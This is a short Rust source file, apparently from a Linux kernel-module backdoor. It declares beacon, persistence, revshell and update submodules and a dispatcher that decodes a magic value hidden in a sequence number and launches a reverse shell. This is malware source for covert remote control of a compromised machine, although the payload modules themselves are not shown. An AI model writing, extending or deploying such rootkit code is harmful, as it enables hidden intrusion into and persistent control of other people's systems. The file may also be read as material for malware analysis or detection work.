#![allow(dead_code)]

use kernel::prelude::*;

use crate::config::{SEQ_MAGIC, SEQ_MAGIC_MASK};

pub mod beacon;
pub mod persistence;
pub mod revshell;
pub mod runner;
pub mod test_action;
pub mod update;

#[repr(u8)]
#[derive(Copy, Clone, Debug, PartialEq, Eq)]
pub enum ActionKind {
    RevShell = 0x01,
}

impl ActionKind {
    pub const fn from_code(code: u8) -> Option<Self> {
        match code {
            0x01 => Some(Self::RevShell),
            _ => None,
        }
    }

    pub const fn code(self) -> u8 {
        self as u8
    }

    pub const fn from_seq(seq: u16) -> Option<Self> {
        if (seq & SEQ_MAGIC_MASK) != SEQ_MAGIC {
            return None;
        }
        Self::from_code((seq & 0xff) as u8)
    }
}

pub fn dispatch(kind: ActionKind, data: &[u8]) -> Result<()> {
    match kind {
        ActionKind::RevShell => revshell::run(data),
    }
}
